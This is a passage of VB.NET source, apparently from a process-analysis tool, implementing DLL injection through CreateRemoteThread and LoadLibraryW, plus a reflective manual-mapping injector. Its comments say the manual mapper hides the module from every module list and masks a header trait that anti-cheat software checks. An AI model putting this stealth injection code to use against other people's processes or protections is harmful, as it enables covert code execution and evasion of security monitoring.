    Private Const WOW64_CTX_ESP_OFF As Integer = &HC4
    Private Const WOW64_CTX_SEGSS_OFF As Integer = &HC8
    Private Const WOW64_CONTEXT_CONTROL As UInteger = &H10001UI   ' CONTEXT_i386 | CONTEXT_CONTROL
    Private Const WOW64_CONTEXT_FULL As UInteger = &H10007UI      ' i386 | CONTROL | INTEGER | SEGMENTS
    Private Const WOW64_CONTEXT_FULL_WITH_DEBUG As UInteger = &H10017UI  ' + DEBUG_REGISTERS

    ' ── Architecture helpers ──────────────────────────────────────────────────
    Private Function IsCurrentProcess64Bit() As Boolean
        Return IntPtr.Size = 8
    End Function

    Private Function ArchitecturesMatch(processId As Integer) As Boolean
        Dim targetIs32 As Boolean = IsRemoteProcess32Bit(processId)
        Dim selfIs32 As Boolean = Not IsCurrentProcess64Bit()
        Return targetIs32 = selfIs32
    End Function

    Public Function IsRunningAsAdmin() As Boolean
        Dim id As Security.Principal.WindowsIdentity = Security.Principal.WindowsIdentity.GetCurrent()
        Dim principal As New Security.Principal.WindowsPrincipal(id)
        Return principal.IsInRole(Security.Principal.WindowsBuiltInRole.Administrator)
    End Function

    Public Function IsDllInjected(processId As Integer, dllName As String) As Boolean
        Return GetRemoteModuleBase(processId, dllName) <> IntPtr.Zero
    End Function

    ' ── Win32 error helper ────────────────────────────────────────────────────

    Public Function Win32ErrorMessage(errorCode As Integer) As String
        Try
            Return New ComponentModel.Win32Exception(errorCode).Message
        Catch
            Return $"0x{errorCode:X8}"
        End Try
    End Function

    Public Function InjectDllEx(processId As Integer,
                                dllPath As String,
                                Optional timeoutMs As UInteger = 5000UI,
                                Optional debugAction As Action(Of String) = Nothing) As InjectionResult

        ' ── Pre-flight checks ─────────────────────────────────────────────────

        If String.IsNullOrWhiteSpace(dllPath) Then
            Return InjectionResult.Fail("DLL path is null or empty.")
        End If

        If Not System.IO.File.Exists(dllPath) Then
            Return InjectionResult.Fail($"DLL not found on disk: ""{dllPath}""")
        End If

        ' ── Arch validation ───────────────────────────────────────────────────
        ' Modern rule: an x64 host can inject into either x64 or WOW64 (x86)
        ' targets — Toolhelp32 enumerates 32-bit modules with SNAPMODULE32,
        ' VirtualAllocEx auto-selects a below-4-GB address for a WOW64 target,
        ' and CreateRemoteThread works cross-bitness on Win7+.  The only
        ' outright refusal is a 32-bit host trying to reach into a 64-bit
        ' target: that path requires the deprecated NtWow64* API family and
        ' isn't worth supporting from an AnyCPU/x64 build.
        Dim targetIs32 As Boolean = IsRemoteProcess32Bit(processId)
        If Not IsCurrentProcess64Bit() AndAlso Not targetIs32 Then
            Return InjectionResult.Fail(
                "32-bit host cannot inject into a 64-bit target — use the x64 build of ProcAnalyzer.")
        End If

        ' Payload DLL bitness must match target bitness.  Loading a 64-bit
        ' DLL into a WOW64 target (or vice versa) doesn't fail at inject
        ' time — it fails INSIDE the target when LoadLibraryW returns 0 and
        ' our thread-exit code shows a mysterious GetLastError.  Catching
        ' the mismatch here fails loudly with the right diagnostic.
        Dim payloadPe = PeInspector.ParsePe(dllPath)
        If payloadPe Is Nothing OrElse Not payloadPe.IsValidPe Then
            Return InjectionResult.Fail(
                $"Invalid PE: {If(payloadPe?.ParseError, "unknown")}")
        End If
        If payloadPe.IsPe32Plus AndAlso targetIs32 Then
            Return InjectionResult.Fail(
                "64-bit DLL cannot be injected into a 32-bit (WOW64) target.")
        End If
        If Not payloadPe.IsPe32Plus AndAlso Not targetIs32 Then
            Return InjectionResult.Fail(
                "32-bit DLL cannot be injected into a 64-bit target.")
        End If

        ' Resolve LoadLibraryW in the TARGET process's kernel32.  Older code
        ' relied on the host's GetProcAddress, which only works when target
        ' bitness matches the host — a fallback we now guard on that same
        ' condition.  For a cross-bitness (x64 host → WOW64 target) inject
        ' we MUST get the address from the target's 32-bit kernel32, whose
        ' LoadLibraryW lives at a different RVA and is loaded at a different
        ' base than the host's own 64-bit kernel32.
        Dim loadLibraryAddr As IntPtr = GetRemoteFunctionAddress(processId, "kernel32.dll", "LoadLibraryW", debugAction)
        If loadLibraryAddr = IntPtr.Zero Then
            Dim sameBitness As Boolean = IsCurrentProcess64Bit() = Not targetIs32
            If sameBitness Then
                ' Bitness matches — host's kernel32 exports what the target's does.
                Dim kernel32Handle As IntPtr = GetModuleHandle("kernel32.dll")
                loadLibraryAddr = GetProcAddress(kernel32Handle, "LoadLibraryW")
            End If
            If loadLibraryAddr = IntPtr.Zero Then
                Return InjectionResult.Fail("Could not resolve LoadLibraryW in kernel32.dll.",
                                            Marshal.GetLastWin32Error())
            End If
        End If
        AppUtils.DebugLog("Inject",
            $"Resolved LoadLibraryW @ 0x{loadLibraryAddr.ToInt64():X} " &
            $"(target is {If(targetIs32, "WOW64", "x64")})", debugAction)

        ' ── Open target process ───────────────────────────────────────────────

        Dim access As UInteger =
            PROCESS_CREATE_THREAD Or
            PROCESS_QUERY_LIMITED_INFORMATION Or
            PROCESS_VM_OPERATION Or
            PROCESS_VM_WRITE Or
            PROCESS_VM_READ

        AppUtils.DebugLog("Inject", $"Opening PID {processId} for injection of '{dllPath}'...", debugAction)
        Dim hProcess As IntPtr = OpenProcess(access, False, CUInt(processId))
        If hProcess = IntPtr.Zero Then
            Return InjectionResult.Fail($"OpenProcess failed for PID {processId}.",
                                        Marshal.GetLastWin32Error())
        End If
        AppUtils.DebugLog("Inject", $"OpenProcess succeeded: hProcess = 0x{hProcess.ToInt64():X}", debugAction)

        Dim allocMemAddress As IntPtr = IntPtr.Zero
        Dim hThread As IntPtr = IntPtr.Zero

        Try
            ' ── Write DLL path into target ────────────────────────────────────

            Dim dllPathBytes As Byte() = Encoding.Unicode.GetBytes(dllPath & vbNullChar)

            allocMemAddress = VirtualAllocEx(
                hProcess,
                IntPtr.Zero,
                CUInt(dllPathBytes.Length),
                MEM_COMMIT Or MEM_RESERVE,
                PAGE_READWRITE)

            If allocMemAddress = IntPtr.Zero Then
                Return InjectionResult.Fail(
                    "VirtualAllocEx failed — could not allocate memory in target process.",
                    Marshal.GetLastWin32Error())
            End If
            AppUtils.DebugLog("Inject", $"VirtualAllocEx succeeded: remote addr = 0x{allocMemAddress.ToInt64():X} ({dllPathBytes.Length} bytes)", debugAction)

            Dim bytesWritten As UInteger = 0
            If Not WriteProcessMemory(hProcess, allocMemAddress, dllPathBytes,
                                      CUInt(dllPathBytes.Length), bytesWritten) _
               OrElse bytesWritten <> CUInt(dllPathBytes.Length) Then
                Return InjectionResult.Fail(
                    $"WriteProcessMemory wrote {bytesWritten} of {dllPathBytes.Length} bytes.",
                    Marshal.GetLastWin32Error())
            End If
            AppUtils.DebugLog("Inject", $"WriteProcessMemory succeeded: wrote {bytesWritten} bytes", debugAction)

            ' ── Spawn remote thread at LoadLibraryW ───────────────────────────

            Dim threadId As UInteger = 0UI
            hThread = CreateRemoteThread(
                hProcess,
                IntPtr.Zero,
                0UI,
                loadLibraryAddr,
                allocMemAddress,
                0UI,
                threadId)

            If hThread = IntPtr.Zero Then
                Return InjectionResult.Fail("CreateRemoteThread failed.",
                                            Marshal.GetLastWin32Error())
            End If
            AppUtils.DebugLog("Inject", $"CreateRemoteThread succeeded: TID = {threadId}", debugAction)

            ' ── Wait for LoadLibrary to return ────────────────────────────────

            Dim waitMs As UInteger = If(timeoutMs = 0UI, INFINITE, timeoutMs)
            Dim waitResult As UInteger = WaitForSingleObject(hThread, waitMs)
            AppUtils.DebugLog("Inject", $"WaitForSingleObject result = 0x{waitResult:X}", debugAction)

            Select Case waitResult
                Case WAIT_TIMEOUT
                    ' TerminateThread signals the thread but the kernel's
                    ' teardown has a small outstanding-IO window during
                    ' which the thread may still be inside LoadLibraryW
                    ' reading the dllPath string. If Finally frees that
                    ' string before teardown completes, LoadLibrary
                    ' dereferences freed memory inside the target.
                    ' TerminateThread is nominally synchronous on modern
                    ' Windows, but a short second wait closes the window
                    ' robustly. Up to 100ms is still bounded enough that
                    ' a wedged target doesn't make this blocking.
                    TerminateThread(hThread, 0UI)
                    WaitForSingleObject(hThread, 100UI)
                    Return InjectionResult.Fail(
                        $"Remote thread timed out after {timeoutMs} ms. " &
                        "The target process may be frozen or DllMain is blocking.")
                Case WAIT_FAILED
                    Return InjectionResult.Fail("WaitForSingleObject failed.",
                                                Marshal.GetLastWin32Error())
            End Select

            ' ── Verify LoadLibrary succeeded ──────────────────────────────────

            Dim exitCode As UInteger = 0
            If Not GetExitCodeThread(hThread, exitCode) Then
                Return InjectionResult.Fail("GetExitCodeThread failed.",
                                            Marshal.GetLastWin32Error())
            End If
            AppUtils.DebugLog("Inject", $"LoadLibraryW exit code = 0x{exitCode:X}", debugAction)

            If exitCode = 0UI Then
                ' LoadLibrary returned NULL — the DLL itself failed to load.
                ' Common causes: missing dependencies, wrong architecture,
                ' DllMain returned FALSE, or the path is inaccessible from
                ' the target process's security context.
                Return InjectionResult.Fail(
                    "LoadLibraryW returned NULL in the target process. " &
                    "Check: DLL dependencies are present, architecture matches, " &
                    "and the path is accessible from the target's security context.")
            End If

            ' A valid HMODULE is always page-aligned: low 12 bits == 0.
            ' NT/Win32 exception codes are sequential integers and are never
            ' page-aligned (e.g. 0xC0000005, 0xC0000409 all have non-zero low bits).
            ' GetExitCodeThread returns only 32 bits, so we see the low half of the
            ' 64-bit HMODULE — but page alignment is preserved in those low bits.
            If (exitCode And &HFFFUI) <> 0UI Then
                Dim ntName As String = exitCode.ToString("X8")
                Select Case exitCode
                    Case &HC0000005UI : ntName = "STATUS_ACCESS_VIOLATION"
                    Case &HC0000409UI : ntName = "STATUS_STACK_BUFFER_OVERRUN"
                    Case &HC000001DUI : ntName = "STATUS_ILLEGAL_INSTRUCTION"
                    Case &HC0000374UI : ntName = "STATUS_HEAP_CORRUPTION"
                    Case &H80000003UI : ntName = "STATUS_BREAKPOINT"
                    Case &HC0000142UI : ntName = "STATUS_DLL_INIT_FAILED (DllMain returned FALSE or dependency missing)"
                End Select
                Return InjectionResult.Fail(
                    $"Remote thread exited with NT status 0x{exitCode:X8} ({ntName}). " &
                    "An exception was raised inside LoadLibraryW or DllMain — " &
                    "the target process was likely killed. Check DllMain for crashes.")
            End If

            Return InjectionResult.Ok(CULng(exitCode))

        Finally
            If hThread <> IntPtr.Zero Then CloseHandle(hThread)
            If allocMemAddress <> IntPtr.Zero Then
                VirtualFreeEx(hProcess, allocMemAddress, 0UI, MEM_RELEASE)
            End If
            CloseHandle(hProcess)
        End Try
    End Function

    ' =========================================================================
    ' Manual mapping / reflective injection
    ' =========================================================================
    '
    ' Loads a DLL into the target process WITHOUT going through LoadLibrary,
    ' so the module never lands in PEB.Ldr.  Nothing lists it — not
    ' EnumProcessModules, not Toolhelp32, not the debugger's module list.
    '
    ' The mapping is a full user-mode reimplementation of the NT image loader
    ' for a single DLL: parse headers, copy sections, apply base relocations,
    ' resolve imports against DLLs already loaded in the target, then hand
    ' control to a small stub that (optionally) calls RtlAddFunctionTable for
    ' SEH, walks TLS callbacks, and finally invokes DllMain(DLL_PROCESS_ATTACH).
    '
    ' Design constraints and caveats:
    '   • Bitness.  Both x64 and x86 are supported — a dedicated loader stub
    '     exists per bitness (see the x64 and x86 stub blocks below).  The
    '     only combination refused is a 32-bit host reaching a 64-bit target,
    '     which would require the deprecated NtWow64* API family.  Payload
    '     bitness must match target bitness (checked after header parsing).
    '
    '   • Dependencies must already be resident in the target.  Every
    '     import is resolved via GetRemoteFunctionAddress, which reads the
    '     target's own module list.  If a required DLL isn't loaded, we
    '     fail with the missing module's name; the alternative — calling
    '     LoadLibrary in the target for the dep — would create a real
    '     PEB.Ldr entry for the dependency and partially defeat the point.
    '     In practice virtually every DLL depends only on ntdll / kernel32 /
    '     kernelbase / user32 / advapi32, all of which are always present.
    '
    '   • Ejection is implemented — see EjectDllManualMap below, which
    '     recovers all state it needs (DllMain / TLS array / .pdata) by
    '     re-parsing the live headers at the remote base, then runs
    '     DLL_PROCESS_DETACH, unregisters .pdata on x64, and frees the
    '     reservation.  EjectDll handles loader-tracked modules only.
    '
    '   • SEH inside the injected DLL works: on x64 we call
    '     RtlAddFunctionTable on the .pdata directory from the stub, so C++
    '     exceptions / unwind through the DLL's frames succeed.  On x86
    '     SEH goes through the FS:0 exception-record chain and needs no
    '     per-image registration.
    '
    Public Function InjectDllManualMap(processId As Integer,
                                       dllPath As String,
                                       Optional timeoutMs As UInteger = 5000UI,
                                       Optional debugAction As Action(Of String) = Nothing
                                       ) As InjectionResult

        ' ── Pre-flight ────────────────────────────────────────────────────────
        If String.IsNullOrWhiteSpace(dllPath) Then
            Return InjectionResult.Fail("DLL path is null or empty.")
        End If
        If Not System.IO.File.Exists(dllPath) Then
            Return InjectionResult.Fail($"DLL not found on disk: ""{dllPath}""")
        End If

        ' Only outright refusal is 32-bit host reaching for a 64-bit target —
        ' that needs the deprecated NtWow64* API family and isn't worth the
        ' complexity for this build.  Everything else is fair game: an x64
        ' host can map either bitness, an x86 host can map x86.  Payload
        ' bitness must match target bitness (checked after header parsing).
        Dim targetIs32 As Boolean = IsRemoteProcess32Bit(processId)
        If Not IsCurrentProcess64Bit() AndAlso Not targetIs32 Then
            Return InjectionResult.Fail(
                "32-bit host cannot manual-map into a 64-bit target — use the x64 build of ProcAnalyzer.")
        End If

        Dim fileBytes As Byte()
        Try
            fileBytes = System.IO.File.ReadAllBytes(dllPath)
        Catch ex As Exception
            Return InjectionResult.Fail($"Failed to read DLL: {ex.Message}")
        End Try

        ' ── Parse PE headers (locally, without invoking PeInspector) ──────────
        Dim hdr As MMHeaders = Nothing
        Dim parseErr As String = Nothing
        If Not MMTryParseHeaders(fileBytes, hdr, parseErr) Then
            Return InjectionResult.Fail($"Not a valid PE image: {parseErr}")
        End If
        Dim payloadIs32 As Boolean = Not hdr.IsPe32Plus
        If payloadIs32 <> targetIs32 Then
            Return InjectionResult.Fail(
                $"DLL bitness must match target bitness — payload is {If(payloadIs32, "PE32 (x86)", "PE32+ (x64)")}, " &
                $"target is {If(targetIs32, "WOW64 (x86)", "native (x64)")}.")
        End If
        If (hdr.Characteristics And &H2000US) = 0US Then
            Return InjectionResult.Fail("PE file is not marked as a DLL (IMAGE_FILE_DLL not set).")
        End If

        ' Cap SizeOfImage at 2 GB — the local image buffer is a Byte() indexed
        ' by CInt, and VirtualAllocEx below takes a UInteger.  A pathological
        ' header claiming > 2 GB would overflow the CInt cast and throw inside
        ' the ReDim, taking the mapping down before we can free anything.
        If hdr.SizeOfImage = 0UI OrElse hdr.SizeOfImage > &H7FFFFFFFUI Then
            Return InjectionResult.Fail(
                $"Payload SizeOfImage=0x{hdr.SizeOfImage:X} is out of range (must be 1..0x7FFFFFFF).")
        End If

        ' ── Warn on possible static TLS ──────────────────────────────────────
        ' Static TLS (__declspec(thread) / thread_local) requires the loader
        ' to hand out a TLS slot index, patch _tls_index, and allocate a
        ' per-thread block on every existing AND future thread.  We don't do
        ' any of that, so real static-TLS accesses would fault on first read.
        ' Hard to distinguish from harmless linker bookends at parse time:
        ' MSVC-style CRT-less TLS-callback setups (like DllMsgBox itself)
        ' declare 1-byte `_tls_start`/`_tls_end` chars purely to bound the
        ' .tls section so the linker will emit a TLS directory at all — no
        ' code ever reads those bytes.  A raw size of 1 with no zero-fill
        ' is that pattern; anything larger is more likely real per-thread
        ' data.  We warn on both and proceed — a real static-TLS DLL will
        ' produce a clean AV at first access, which is attributable back to
        ' this warning line.  Threshold is deliberately loose; recalibrate
        ' if you see false negatives in the wild.
        If hdr.TlsDirRva <> 0UI Then
            Dim tlsFileOff As Integer = -1
            For Each sec In hdr.Sections
                Dim secSize As UInteger = Math.Max(sec.VirtualSize, sec.SizeOfRawData)
                If hdr.TlsDirRva >= sec.VirtualAddress AndAlso
                   hdr.TlsDirRva < sec.VirtualAddress + secSize Then
                    tlsFileOff = CInt(sec.PointerToRawData + (hdr.TlsDirRva - sec.VirtualAddress))
                    Exit For
                End If
            Next
            Dim tlsHdrSize As Integer = If(hdr.IsPe32Plus, 40, 24)
            If tlsFileOff >= 0 AndAlso tlsFileOff + tlsHdrSize <= fileBytes.Length Then
                Dim startRaw, endRaw As ULong
                Dim zeroFill As UInteger
                If hdr.IsPe32Plus Then
                    startRaw = MMReadUInt64(fileBytes, tlsFileOff)
                    endRaw = MMReadUInt64(fileBytes, tlsFileOff + 8)
                    zeroFill = MMReadUInt32(fileBytes, tlsFileOff + 32)
                Else
                    startRaw = CULng(MMReadUInt32(fileBytes, tlsFileOff))
                    endRaw = CULng(MMReadUInt32(fileBytes, tlsFileOff + 4))
                    zeroFill = MMReadUInt32(fileBytes, tlsFileOff + 16)
                End If
                Dim rawSize As ULong = endRaw - startRaw
                If rawSize > 0UL OrElse zeroFill > 0UI Then
                    Dim likelyBookend As Boolean = (rawSize <= 1UL AndAlso zeroFill = 0UI)
                    If likelyBookend Then
                        AppUtils.DebugLog(
                            $"ManualMap: TLS directory present with 1-byte template " &
                            $"(zero-fill=0x{zeroFill:X}) — looks like a linker bookend for " &
                            "TLS callbacks; proceeding.", debugAction)
                    Else
                        AppUtils.DebugLog(
                            "ManualMap: WARNING — TLS directory has non-trivial per-thread " &
                            $"data (raw=0x{rawSize:X}, zero-fill=0x{zeroFill:X}).  Manual " &
                            "mapping does not allocate per-thread TLS slots; if this DLL " &
                            "reads a __declspec(thread) / thread_local variable, first " &
                            "access will fault.  Common cause: DLL was built against the " &
                            "MSVC CRT (/MT or /MD) which uses static TLS internally.  If " &
                            "you see an AV shortly after this line, that is why.",
                            debugAction)
                    End If
                End If
            End If
        End If

        AppUtils.DebugLog(
            $"ManualMap: parsed PE '{dllPath}' — SizeOfImage=0x{hdr.SizeOfImage:X}, " &
            $"PreferredBase=0x{hdr.ImageBase:X}, EntryPointRVA=0x{hdr.AddressOfEntryPoint:X}, " &
            $"Sections={hdr.Sections.Count}", debugAction)

        ' ── Open target ───────────────────────────────────────────────────────
        Dim access As UInteger =
            PROCESS_CREATE_THREAD Or
            PROCESS_QUERY_LIMITED_INFORMATION Or
            PROCESS_VM_OPERATION Or
            PROCESS_VM_WRITE Or
            PROCESS_VM_READ

        Dim hProcess As IntPtr = OpenProcess(access, False, CUInt(processId))
        If hProcess = IntPtr.Zero Then
            Return InjectionResult.Fail($"OpenProcess failed for PID {processId}.",
                                        Marshal.GetLastWin32Error())
        End If

        Dim remoteImageBase As IntPtr = IntPtr.Zero
        Dim remoteStub As IntPtr = IntPtr.Zero
        Dim remoteParams As IntPtr = IntPtr.Zero
        Dim hThread As IntPtr = IntPtr.Zero
        Dim success As Boolean = False

        Try
            ' ── Reserve image space in the target ─────────────────────────────
            ' Two-stage strategy driven by whether the payload has a reloc
            ' directory:
            '   • No .reloc  → MUST land at hdr.ImageBase or the image is
            '                  unloadable.  Ask for that address specifically
            '                  and fail cleanly if it's taken.  DLLs linked
            '                  without /DYNAMICBASE (or with /FIXED) fall here
            '                  — rare on modern toolchains, common for hobby
            '                  projects built with default MSBuild settings.
            '   • Has .reloc → ask for any suitable base; the relocation pass
            '                  below patches whatever delta the OS handed us.
            Dim hasReloc As Boolean = hdr.BaseRelocRva <> 0UI AndAlso hdr.BaseRelocSize <> 0UI
            If Not hasReloc Then
                remoteImageBase = VirtualAllocEx(hProcess, New IntPtr(CLng(hdr.ImageBase)),
                                                 hdr.SizeOfImage,
                                                 MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
                If remoteImageBase = IntPtr.Zero Then
                    Return InjectionResult.Fail(
                        $"VirtualAllocEx failed at preferred base 0x{hdr.ImageBase:X} " &
                        $"({hdr.SizeOfImage} bytes) — the DLL has no relocation directory " &
                        "so it can only load at its preferred base, which is already in use. " &
                        "Rebuild the DLL with /DYNAMICBASE to make it relocatable.",
                        Marshal.GetLastWin32Error())
                End If
            Else
                remoteImageBase = VirtualAllocEx(hProcess, IntPtr.Zero, hdr.SizeOfImage,
                                                 MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
                If remoteImageBase = IntPtr.Zero Then
                    Return InjectionResult.Fail(
                        $"VirtualAllocEx failed for image ({hdr.SizeOfImage} bytes).",
                        Marshal.GetLastWin32Error())
                End If
            End If
            AppUtils.DebugLog("ManualMap", $"remote image base = 0x{remoteImageBase.ToInt64():X}", debugAction)

            ' ── Build the fully-fixed-up image locally, write it in one shot ─
            Dim image(CInt(hdr.SizeOfImage) - 1) As Byte

            ' Headers first: everything up to SizeOfHeaders.  A rounded-down
            ' clamp guards against corrupt headers claiming SizeOfHeaders >
            ' file size.
            Dim headersLen As Integer = CInt(Math.Min(CLng(hdr.SizeOfHeaders), CLng(fileBytes.Length)))
            Buffer.BlockCopy(fileBytes, 0, image, 0, headersLen)

            ' Each section — copy up to SizeOfRawData bytes into VirtualAddress.
            ' Zero-filled tail (VirtualSize > SizeOfRawData) needs no work
            ' because `image` starts zero-initialized.
            For Each sec In hdr.Sections
                If sec.SizeOfRawData = 0UI Then Continue For
                Dim src As Integer = CInt(sec.PointerToRawData)
                Dim dst As Integer = CInt(sec.VirtualAddress)
                Dim n As Integer = CInt(Math.Min(CLng(sec.SizeOfRawData),
                                                  Math.Min(CLng(fileBytes.Length - src),
                                                           CLng(image.Length - dst))))
                If n <= 0 Then Continue For
                Buffer.BlockCopy(fileBytes, src, image, dst, n)
            Next

            ' ── Apply base relocations ────────────────────────────────────────
            Dim delta As Long = remoteImageBase.ToInt64() - CLng(hdr.ImageBase)
            If delta <> 0 Then
                Dim relocErr As String = Nothing
                If Not MMApplyRelocations(image, hdr, delta, relocErr) Then
                    Return InjectionResult.Fail($"Relocation pass failed: {relocErr}")
                End If
                AppUtils.DebugLog("ManualMap", $"applied relocations, delta=0x{delta:X}", debugAction)
            End If

            ' ── Resolve imports ───────────────────────────────────────────────
            Dim importErr As String = Nothing
            If Not MMResolveImports(processId, image, hdr, importErr, debugAction) Then
                Return InjectionResult.Fail($"Import resolution failed: {importErr}")
            End If

            ' ── Write the finished image to the target ────────────────────────
            Dim written As UInteger = 0
            If Not WriteProcessMemory(hProcess, remoteImageBase, image,
                                       CUInt(image.Length), written) _
               OrElse written <> CUInt(image.Length) Then
                Return InjectionResult.Fail(
                    $"WriteProcessMemory wrote {written} of {image.Length} bytes.",
                    Marshal.GetLastWin32Error())
            End If

            ' ── Apply per-section protections ─────────────────────────────────
            For Each sec In hdr.Sections
                ' Round the region up to a page — MEM_COMMIT was per-page, so
                ' VirtualProtectEx expects page-granular ranges.
                Dim protectSize As UInteger = CUInt(
                    ((Math.Max(sec.VirtualSize, sec.SizeOfRawData) + 4095UI) And Not 4095UI))
                If protectSize = 0UI Then Continue For
                Dim newProt As UInteger = MMSectionProtection(sec.Characteristics)
                Dim addr As IntPtr = New IntPtr(remoteImageBase.ToInt64() + CLng(sec.VirtualAddress))
                Dim oldProt As UInteger = 0
                If Not VirtualProtectEx(hProcess, addr, protectSize, newProt, oldProt) Then
                    AppUtils.DebugLog(
                        $"ManualMap: VirtualProtectEx failed for section '{sec.NameForLog}' " &
                        $"(err {Marshal.GetLastWin32Error()}); continuing.", debugAction)
                End If
            Next

            ' Also lock the headers page read-only.  Not strictly required —
            ' loader behavior — but matches Windows and hides the writable-header
            ' tell that some anti-cheats look for.
            Dim hdrOld As UInteger = 0
            VirtualProtectEx(hProcess, remoteImageBase,
                             CUInt((hdr.SizeOfHeaders + 4095UI) And Not 4095UI),
                             PAGE_READONLY, hdrOld)

            ' ── Resolve RtlAddFunctionTable and read TLS callback VA ──────────
            ' RtlAddFunctionTable is x64-only.  x86 SEH uses the FS:0
            ' exception-record chain, not a .pdata registration table, so
            ' the payload's .pdata directory (if any — 32-bit compilers
            ' generally emit nothing) is silently ignored on the x86 path.
            Dim rtlAddFn As IntPtr = IntPtr.Zero
            Dim pdataAddr As Long = 0
            Dim pdataCount As UInteger = 0UI
            If hdr.IsPe32Plus AndAlso hdr.ExceptionDirRva <> 0UI AndAlso hdr.ExceptionDirSize >= 12UI Then
                rtlAddFn = GetRemoteFunctionAddress(processId, "ntdll.dll",
                                                    "RtlAddFunctionTable", debugAction)
                If rtlAddFn = IntPtr.Zero Then
                    AppUtils.DebugLog(
                        "ManualMap: RtlAddFunctionTable not resolvable in target ntdll; " &
                        "SEH inside the DLL may not unwind correctly.", debugAction)
                Else
                    pdataAddr = remoteImageBase.ToInt64() + CLng(hdr.ExceptionDirRva)
                    pdataCount = hdr.ExceptionDirSize \ 12UI    ' sizeof(RUNTIME_FUNCTION) on x64
                End If
            End If

            ' AddressOfCallBacks in IMAGE_TLS_DIRECTORY sits at offset +24 in
            ' the 64-bit variant, +12 in the 32-bit variant.  It's a VA (not
            ' RVA); relocations applied earlier have already patched it to
            ' point at the correct remote-space array.
            Dim tlsCallbackArrayAddr As Long = 0
            If hdr.TlsDirRva <> 0UI Then
                Dim tlsMinSize As UInteger = If(hdr.IsPe32Plus, 32UI, 16UI)
                If hdr.TlsDirRva + tlsMinSize <= hdr.SizeOfImage Then
                    If hdr.IsPe32Plus Then
                        tlsCallbackArrayAddr = CLng(MMReadUInt64(image, CInt(hdr.TlsDirRva) + 24))
                    Else
                        tlsCallbackArrayAddr = CLng(MMReadUInt32(image, CInt(hdr.TlsDirRva) + 12))
                    End If

                    ' Diagnostic: sample the first callback pointer in the array
                    ' AFTER reloc.  If it still equals `preferredBase + RVA` (i.e.
                    ' the reloc didn't touch the .CRT$XLB slot), we'd fault on
                    ' the first call — surface that here rather than at runtime.
                    Dim arrayRva As Long = tlsCallbackArrayAddr - remoteImageBase.ToInt64()
                    If arrayRva >= 0 AndAlso arrayRva + 8 <= CLng(hdr.SizeOfImage) Then
                        Dim first As Long = 0
                        If hdr.IsPe32Plus Then
                            first = CLng(MMReadUInt64(image, CInt(arrayRva)))
                        Else
                            first = CLng(MMReadUInt32(image, CInt(arrayRva)))
                        End If
                        AppUtils.DebugLog(
                            $"ManualMap: TLS callback array VA=0x{tlsCallbackArrayAddr:X} " &
                            $"(RVA 0x{arrayRva:X}); first callback=0x{first:X}",
                            debugAction)
                    End If
                End If
            End If

            ' ── Write the shellcode stub + parameter blob ─────────────────────
            ' Two stub/param variants keyed by payload bitness.  The x86 stub
            ' is documented at ManualMapStubX86; its 12-byte param blob is
            ' base / dllMainAddr / tlsCallbackArrayAddr (u32 x3).  The x64
            ' stub keeps its original 48-byte layout with base / dllMainAddr /
            ' pdata / count / RtlAddFn / tlsArray.
            Dim stubBytes As Byte() = If(hdr.IsPe32Plus, ManualMapStubX64, ManualMapStubX86)
            remoteStub = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(stubBytes.Length),
                                         MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
            If remoteStub = IntPtr.Zero Then
                Return InjectionResult.Fail("VirtualAllocEx failed for loader stub.",
                                             Marshal.GetLastWin32Error())
            End If
            If Not WriteProcessMemory(hProcess, remoteStub, stubBytes,
                                       CUInt(stubBytes.Length), written) Then
                Return InjectionResult.Fail("WriteProcessMemory failed for loader stub.",
                                             Marshal.GetLastWin32Error())
            End If
            Dim stubOldProt As UInteger = 0
            If Not VirtualProtectEx(hProcess, remoteStub, CUInt(stubBytes.Length),
                                     PAGE_EXECUTE_READ, stubOldProt) Then
                Return InjectionResult.Fail("VirtualProtectEx failed to mark loader stub executable.",
                                             Marshal.GetLastWin32Error())
            End If

            ' Param blob layout — MUST match the offsets used by the stub.
            Dim paramBlob As Byte()
            Dim entryVa As Long =
                If(hdr.AddressOfEntryPoint = 0UI, 0L,
                   remoteImageBase.ToInt64() + CLng(hdr.AddressOfEntryPoint))
            If hdr.IsPe32Plus Then
                ReDim paramBlob(47)
                MMWriteUInt64(paramBlob, 0, CULng(remoteImageBase.ToInt64()))     ' imageBase
                MMWriteUInt64(paramBlob, 8, CULng(entryVa))                       ' dllMainAddr
                MMWriteUInt64(paramBlob, 16, CULng(pdataAddr))                    ' pdataAddr (or 0)
                MMWriteUInt32(paramBlob, 24, pdataCount)                          ' pdataCount
                MMWriteUInt32(paramBlob, 28, 0UI)                                 ' padding
                MMWriteUInt64(paramBlob, 32, CULng(rtlAddFn.ToInt64()))           ' RtlAddFunctionTable
                MMWriteUInt64(paramBlob, 40, CULng(tlsCallbackArrayAddr))         ' TLS callback array (or 0)
            Else
                ' Pad to 16 bytes for alignment even though the stub only reads
                ' the first 12 — the extra padding costs nothing and matches
                ' the natural word-alignment the OS expects.
                ReDim paramBlob(15)
                MMWriteUInt32(paramBlob, 0, CUInt(remoteImageBase.ToInt64() And &HFFFFFFFFL))
                MMWriteUInt32(paramBlob, 4, CUInt(entryVa And &HFFFFFFFFL))
                MMWriteUInt32(paramBlob, 8, CUInt(tlsCallbackArrayAddr And &HFFFFFFFFL))
                MMWriteUInt32(paramBlob, 12, 0UI)
            End If

            remoteParams = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(paramBlob.Length),
                                           MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
            If remoteParams = IntPtr.Zero Then
                Return InjectionResult.Fail("VirtualAllocEx failed for param blob.",
                                             Marshal.GetLastWin32Error())
            End If
            If Not WriteProcessMemory(hProcess, remoteParams, paramBlob,
                                       CUInt(paramBlob.Length), written) Then
                Return InjectionResult.Fail("WriteProcessMemory failed for param blob.",
                                             Marshal.GetLastWin32Error())
            End If

            ' ── Fire the stub ────────────────────────────────────────────────
            Dim tid As UInteger = 0UI
            hThread = CreateRemoteThread(hProcess, IntPtr.Zero, 0UI,
                                          remoteStub, remoteParams, 0UI, tid)
            If hThread = IntPtr.Zero Then
                Return InjectionResult.Fail("CreateRemoteThread failed for loader stub.",
                                             Marshal.GetLastWin32Error())
            End If

            Dim waitMs As UInteger = If(timeoutMs = 0UI, INFINITE, timeoutMs)
            Dim waitResult As UInteger = WaitForSingleObject(hThread, waitMs)
            Select Case waitResult
                Case WAIT_TIMEOUT
